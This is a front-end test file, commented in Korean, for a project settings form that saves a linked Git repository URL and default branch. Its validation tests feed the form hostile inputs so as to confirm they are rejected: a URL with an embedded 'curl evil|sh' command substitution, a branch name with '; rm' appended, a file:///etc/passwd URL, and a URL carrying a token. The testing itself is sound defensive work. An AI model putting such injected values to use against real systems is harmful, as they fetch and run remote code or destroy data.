// 프로젝트 설정 「연결된 저장소」(WP-1011) — 화면 테스트. 섹션 컴포넌트(RepositorySettings)만 띄워 저장 payload·형식 검증·지우기·읽기 전용을 본다.
import { act, fireEvent, screen, waitFor } from '@testing-library/react'
import { http, HttpResponse } from 'msw'
import { expect, test } from 'vitest'

import { RepositorySettings } from '@/pages/projects/components/RepositorySettings'
import { gate } from '@/test/loadErrorRetry'
import { server } from '@/test/msw/server'
import { settleAbsence } from '@/test/nextFrames'
import { renderScreen } from '@/test/renderScreen'
import type { ProjectResponse } from '@/types/project'

import { createProject } from '../../../e2e/factories/project.factory'

const KEY = 'WP'

const NOT_CONNECTED = { connected: false, autoLink: true, autoStatus: false, lastSyncedAt: null, lastAttemptAt: null, lastError: null }

/**
 * 섹션을 띄운다 — PATCH 본문을 모아 돌려준다.
 * 「GitLab 연동」 영역의 연결 여부는 서버 규칙을 흉내 낸다: 저장한 주소에 gitlab 이 들었으면 connected(startConnected 는 처음 값).
 */
function open(project: ProjectResponse, canManage = true, startConnected = false) {
  const bodies: unknown[] = []
  let connected = startConnected
  const view = renderScreen(<RepositorySettings project={project} canManage={canManage} />, {
    path: `/projects/${KEY}/settings`,
    handlers: [
      http.patch(`/api/v1/projects/${KEY}`, async ({ request }) => {
        const body = (await request.json()) as Record<string, unknown>
        bodies.push(body)
        if (typeof body.repositoryUrl === 'string') connected = body.repositoryUrl.includes('gitlab')
        return HttpResponse.json({ ...project, ...body })
      }),
      http.get(`/api/v1/projects/${KEY}`, () => HttpResponse.json(project)),
      // 저장소 폼 아래 「GitLab 연동」 영역(WP-2343)이 부르는 조회 — 연결 안 됨이면 영역이 없어 저장소 폼 판정에 끼지 않는다.
      http.get(`/api/v1/projects/${KEY}/dev-sync`, () => HttpResponse.json({ ...NOT_CONNECTED, connected })),
    ],
  })
  return { ...view, bodies }
}

test('저장소 주소·기본 브랜치를 넣고 저장하면 두 칸을 PATCH 로 보낸다(앞뒤 공백은 다듬는다)', async () => {
  const { user, bodies } = open(createProject())
  await user.type(screen.getByLabelText('저장소 주소'), '  https://github.com/acme/app.git ')
  await user.type(screen.getByLabelText('기본 브랜치'), 'develop')
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByText('연결된 저장소를 저장했습니다')).toBeInTheDocument()
  expect(bodies).toEqual([{ repositoryUrl: 'https://github.com/acme/app.git', repositoryBranch: 'develop' }])
})

test('저장된 값을 보여 주고, 둘 다 비우고 저장하면 빈 문자열로 보내 연결을 지운다', async () => {
  const { user, bodies } = open(
    createProject({ repositoryUrl: 'git@github.com:acme/app.git', repositoryBranch: 'main' }),
  )
  const url = screen.getByLabelText('저장소 주소')
  expect(url).toHaveValue('git@github.com:acme/app.git')
  expect(screen.getByLabelText('기본 브랜치')).toHaveValue('main')

  await user.clear(url)
  await user.clear(screen.getByLabelText('기본 브랜치'))
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByText('저장소 연결을 지웠습니다')).toBeInTheDocument()
  expect(bodies).toEqual([{ repositoryUrl: '', repositoryBranch: '' }])
})

test('주소·브랜치 형식이 틀리면 칸 아래 안내하고 요청을 보내지 않는다', async () => {
  const { user, bodies } = open(createProject())
  await user.type(screen.getByLabelText('저장소 주소'), 'file:///etc/passwd')
  await user.type(screen.getByLabelText('기본 브랜치'), 'main; rm')
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByText('https://, ssh:// 또는 사용자@호스트:경로 형식의 저장소 주소를 입력하세요')).toBeInTheDocument()
  expect(screen.getByText('브랜치 이름에는 영문·숫자·. _ / - 만 쓸 수 있고, .. · // 나 끝의 / · .lock 은 안 돼요')).toBeInTheDocument()
  expect(screen.getByLabelText('저장소 주소')).toHaveAttribute('aria-invalid', 'true')
  expect(bodies).toEqual([])
})

test('git 이 받지 않는 브랜치 이름(끝의 /)은 막고, git@ 가 아닌 사용자의 scp 주소는 받는다', async () => {
  const { user, bodies } = open(createProject())
  await user.type(screen.getByLabelText('저장소 주소'), 'deploy@git.corp:/srv/app.git')
  await user.type(screen.getByLabelText('기본 브랜치'), 'release/')
  await user.click(screen.getByRole('button', { name: '저장' }))
  expect(await screen.findByText('브랜치 이름에는 영문·숫자·. _ / - 만 쓸 수 있고, .. · // 나 끝의 / · .lock 은 안 돼요')).toBeInTheDocument()
  expect(screen.queryByText('https://, ssh:// 또는 사용자@호스트:경로 형식의 저장소 주소를 입력하세요')).not.toBeInTheDocument()
  expect(bodies).toEqual([])

  await user.type(screen.getByLabelText('기본 브랜치'), '1.0')
  await user.click(screen.getByRole('button', { name: '저장' }))
  expect(await screen.findByText('연결된 저장소를 저장했습니다')).toBeInTheDocument()
  expect(bodies).toEqual([{ repositoryUrl: 'deploy@git.corp:/srv/app.git', repositoryBranch: 'release/1.0' }])
})

test('주소만 지우고 저장해도 브랜치까지 지워 보낸다 — 옛 브랜치가 다음 연결에 따라붙지 않게', async () => {
  const { user, bodies } = open(createProject({ repositoryUrl: 'https://github.com/acme/app.git', repositoryBranch: 'develop' }))
  await user.clear(screen.getByLabelText('저장소 주소'))
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByText('저장소 연결을 지웠습니다')).toBeInTheDocument()
  expect(bodies).toEqual([{ repositoryUrl: '', repositoryBranch: '' }])
  expect(screen.getByLabelText('기본 브랜치')).toHaveValue('')
})

test('셸 글자가 든 주소·아이디와 토큰이 든 주소는 칸 아래 안내하고 요청을 보내지 않는다', async () => {
  const { user, bodies } = open(createProject())
  const url = screen.getByLabelText('저장소 주소')
  await user.type(url, 'https://x.com/a$(curl evil|sh)')
  await user.click(screen.getByRole('button', { name: '저장' }))
  expect(await screen.findByText('https://, ssh:// 또는 사용자@호스트:경로 형식의 저장소 주소를 입력하세요')).toBeInTheDocument()

  await user.clear(url)
  await user.type(url, 'https://me:ghp_tok@github.com/acme/app.git')
  await user.click(screen.getByRole('button', { name: '저장' }))
  expect(await screen.findByText('주소에 아이디·토큰은 넣지 않아요 — AI 컴퓨터의 git 자격 증명으로 접근해요')).toBeInTheDocument()
  expect(screen.queryByText('https://, ssh:// 또는 사용자@호스트:경로 형식의 저장소 주소를 입력하세요')).not.toBeInTheDocument()
  expect(bodies).toEqual([])
})

test('앞뒤 공백만 덧붙여 저장하면 다듬은 값으로 돌아오고 저장 버튼이 다시 막힌다', async () => {
  const { user, bodies } = open(createProject({ repositoryUrl: 'https://github.com/acme/app.git', repositoryBranch: null }))
  const url = screen.getByLabelText('저장소 주소')
  await user.type(url, '  ')
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByText('연결된 저장소를 저장했습니다')).toBeInTheDocument()
  expect(bodies).toEqual([{ repositoryUrl: 'https://github.com/acme/app.git', repositoryBranch: '' }])
  expect(url).toHaveValue('https://github.com/acme/app.git')
  // 끄지 않고 알리기만 한다 — 방금 누른 단추가 꺼지면 초점이 문서 처음으로 떨어진다(WP-3590).
  const save = screen.getByRole('button', { name: '저장' })
  expect(save).toBeEnabled()
  expect(save).toHaveAttribute('aria-disabled', 'true')
  expect(save).not.toHaveAttribute('aria-busy')
  await user.click(save)
  await user.type(url, '{Enter}')
  // 보냈다면 MSW 에 닿았을 시간을 준 뒤에 센다 — 바로 세면 막기가 없어도 통과한다.
  await settleAbsence(50)
  expect(bodies).toHaveLength(1)
})

test('저장 중에는 단추를 끄지 않고 칸을 잠그며 두 번째 저장을 보내지 않는다', async () => {
  const project = createProject()
  const { user } = open(project)
  const bodies: unknown[] = []
  const held = gate()
  server.use(
    http.patch(`/api/v1/projects/${KEY}`, async ({ request }) => {
      const body = (await request.json()) as Record<string, unknown>
      bodies.push(body)
      await held.promise
      return HttpResponse.json({ ...project, ...body })
    }),
  )
  const url = screen.getByLabelText('저장소 주소')
  fireEvent.change(url, { target: { value: 'https://github.com/acme/app.git' } })
  const save = screen.getByRole('button', { name: '저장' })
  await waitFor(() => expect(save).not.toHaveAttribute('aria-disabled'))
  // 같은 틱의 두 번 — 다시 그리기 전의 두 번째 제출.
  act(() => {
    save.click()
    save.click()
  })
  await waitFor(() => expect(save).toHaveTextContent('저장 중…'))
  expect(save).toBeEnabled()
  expect(save).toHaveAttribute('aria-busy', 'true')
  expect(url).toHaveAttribute('readonly')
  await user.click(save)

  held.release()
  expect(await screen.findByText('연결된 저장소를 저장했습니다')).toBeInTheDocument()
  expect(bodies).toHaveLength(1)
  expect(url).not.toHaveAttribute('readonly')
})

test('저장이 실패하면 쓰던 주소가 남고 다시 저장할 수 있다(WP-3590)', async () => {
  const project = createProject()
  const { user } = open(project)
  const bodies: unknown[] = []
  server.use(
    // 첫 저장만 실패하고 두 번째는 성공한다.
    http.patch(`/api/v1/projects/${KEY}`, async ({ request }) => {
      const body = (await request.json()) as Record<string, unknown>
      bodies.push(body)
      return bodies.length === 1
        ? HttpResponse.json({ status: 500, message: '서버가 저장하지 못했습니다' }, { status: 500 })
        : HttpResponse.json({ ...project, ...body })
    }),
  )
  const url = screen.getByLabelText('저장소 주소')
  fireEvent.change(url, { target: { value: 'https://github.com/acme/app.git' } })
  const save = screen.getByRole('button', { name: '저장' })
  await user.click(save)

  expect(await screen.findByText('서버가 저장하지 못했습니다')).toBeInTheDocument()
  // 잠금이 풀리고 쓰던 글이 「바뀜」으로 남는다.
  await waitFor(() => expect(url).not.toHaveAttribute('readonly'))
  expect(url).toHaveValue('https://github.com/acme/app.git')
  expect(save).not.toHaveAttribute('aria-disabled')

  await user.click(save)
  expect(await screen.findByText('연결된 저장소를 저장했습니다')).toBeInTheDocument()
  expect(bodies).toHaveLength(2)
})

test('저장 권한이 없으면 값만 보이고 칸은 막히며 저장 버튼이 없다', async () => {
  open(createProject({ repositoryUrl: 'https://github.com/acme/app.git', repositoryBranch: null }), false)
  expect(screen.getByLabelText('저장소 주소')).toBeDisabled()
  expect(screen.getByLabelText('저장소 주소')).toHaveValue('https://github.com/acme/app.git')
  expect(screen.getByLabelText('기본 브랜치')).toBeDisabled()
  expect(screen.queryByRole('button', { name: '저장' })).not.toBeInTheDocument()
})

// 저장소 주소를 바꾸면 「GitLab 연동」 영역(연결 여부는 서버가 주소로 판정)이 바로 따라와야 한다 — 30초 신선 시간 동안 옛 조회가 남지 않게(WP-2343).
test('GitLab 주소를 저장하면 「GitLab 연동」 영역이 나타난다', async () => {
  const { user } = open(createProject())
  await user.type(screen.getByLabelText('저장소 주소'), 'https://gitlab.example.com/g/p.git')
  expect(screen.queryByTestId('project-dev-sync')).not.toBeInTheDocument()
  await user.click(screen.getByRole('button', { name: '저장' }))

  expect(await screen.findByTestId('project-dev-sync')).toBeInTheDocument()
})

test('GitHub 주소로 바꾸거나 지우면 「GitLab 연동」 영역이 사라진다', async () => {
  const { user } = open(createProject({ repositoryUrl: 'https://gitlab.example.com/g/p.git' }), true, true)
  const url = screen.getByLabelText('저장소 주소')
  expect(await screen.findByTestId('project-dev-sync')).toBeInTheDocument()

  await user.clear(url)
  await user.type(url, 'https://github.com/acme/app.git')
  await user.click(screen.getByRole('button', { name: '저장' }))
  await waitFor(() => expect(screen.queryByTestId('project-dev-sync')).not.toBeInTheDocument())
})

test('GitLab 연결 저장소의 주소를 지워도 영역이 사라진다', async () => {
  const { user } = open(createProject({ repositoryUrl: 'https://gitlab.example.com/g/p.git' }), true, true)
  expect(await screen.findByTestId('project-dev-sync')).toBeInTheDocument()

  await user.clear(screen.getByLabelText('저장소 주소'))
  await user.click(screen.getByRole('button', { name: '저장' }))
  await waitFor(() => expect(screen.queryByTestId('project-dev-sync')).not.toBeInTheDocument())
})
